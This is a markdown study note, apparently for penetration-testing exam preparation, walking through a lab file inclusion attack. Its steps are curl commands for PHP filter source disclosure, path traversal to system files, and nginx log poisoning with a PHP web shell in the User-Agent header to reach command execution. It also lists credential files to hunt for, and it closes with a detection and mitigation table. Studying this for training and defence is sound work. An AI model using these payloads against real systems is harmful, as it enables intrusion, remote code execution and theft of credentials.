```markdown
---
tags:
  - cpts
  - penetration-testing
  - "File Inclusion"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# File Inclusion Exploitation

> **🎯 Objective:** Assess a web application and use file inclusion techniques to gain remote code execution (RCE) and extract flags.

---

## 📋 Overview

This walkthrough demonstrates the process of exploiting file inclusion vulnerabilities in a web application to achieve RCE and retrieve sensitive information such as flags. The steps include source code disclosure, admin panel discovery, LFI exploitation, log poisoning, and command execution.

**Key Concepts:**
- PHP filter source disclosure
- Hidden functionality discovery
- Path traversal & LFI
- Web server identification
- Log poisoning
- Remote Code Execution (RCE)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
curl "http://TARGET_IP:PORT/index.php?page=about"
```

### Service-Specific Enumeration
```bash
# PHP filter source disclosure
curl "http://TARGET_IP:PORT/index.php?page=php://filter/convert.base64-encode/resource=index"

# Decode and analyze source code
echo 'BASE64_OUTPUT' | base64 -d | grep -i admin
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| PHP filter source disclosure | Reveals application source code | High |
| Hidden functionality discovery | Identifies undocumented features | Medium |
| Path traversal & LFI | Allows file inclusion and path traversal | Critical |
| Web server identification | Determines web server type for further exploitation | Low |
| Log poisoning | Injects malicious code into logs | High |
| Remote Code Execution (RCE) | Executes arbitrary commands on the target system | Critical |

### Misconfiguration Checklist
- [ ] PHP filter source disclosure enabled
- [ ] Hidden admin panel functionality exposed
- [ ] Path traversal vulnerabilities present
- [ ] Web server type identifiable from log files
- [ ] Log poisoning possible via User-Agent header

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: PHP Filter Source Disclosure & LFI
```bash
# Step 6: Test admin panel LFI
curl "http://TARGET_IP:PORT/ilf_admin/index.php?log=../../../../../../../etc/passwd"

# Step 7: Identify web server (Nginx)
curl "http://TARGET_IP:PORT/ilf_admin/index.php?log=../../../../../../../var/log/nginx/access.log"
```

### Attack Vector 2: Log Poisoning & RCE
```bash
# Step 8: Poison User-Agent header
curl -H "User-Agent: <?php system(\$_GET['cmd']); ?>" \
     "http://TARGET_IP:PORT/ilf_admin/index.php?log=../../../../../../../var/log/nginx/access.log"

# Step 9: Execute commands
curl "http://TARGET_IP:PORT/ilf_admin/index.php?log=../../../../../../../var/log/nginx/access.log&cmd=ls /"
```

### Attack Vector 3: Flag Extraction
```bash
# Step 10: Find and read flag
curl "http://TARGET_IP:PORT/ilf_admin/index.php?log=../../../../../../../var/log/nginx/access.log&cmd=cat /flag_*"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Not applicable for this scenario
N/A
```

### Persistence & Lateral Movement
```bash
# Not applicable for this scenario
N/A
```

---

## 🗺️ Exam Mental Model

```text
File Inclusion -> PHP Filter Source Disclosure -> Hidden Admin Panel Discovery -> Path Traversal & LFI -> Log Poisoning -> RCE -> Flag Extraction
```

> [!SUCCESS] File Inclusion Rule of Thumb
> Always check for path traversal and file inclusion vulnerabilities in web applications.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| PHP filter source disclosure | Monitor logs for unusual requests to `php://filter` endpoints | Disable or restrict use of `php://filter` |
| Hidden functionality discovery | Conduct regular security audits and code reviews | Remove undocumented features from production environments |
| Path traversal & LFI | Implement strict input validation and output encoding | Use web application firewalls (WAF) to block suspicious requests |
| Log poisoning | Monitor logs for unexpected User-Agent headers or other anomalies | Harden server configurations to prevent log injection |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PHP filter source disclosure can reveal sensitive information.
> 2. Hidden admin panels often contain exploitable vulnerabilities.
> 3. Path traversal and LFI techniques are critical for gaining RCE.

---

## 🔗 Related Topics

- [[PHP Filter Vulnerabilities]]
- [[Hidden Functionality Discovery]]
- [[Path Traversal & LFI]]
- [[Log Poisoning]]

---

## 🧪 Practice

- [ ] HTB Room: File Inclusion
- [ ] CTF Challenge: Web Exploitation
- [ ] Reproduce exploit manually without tools
```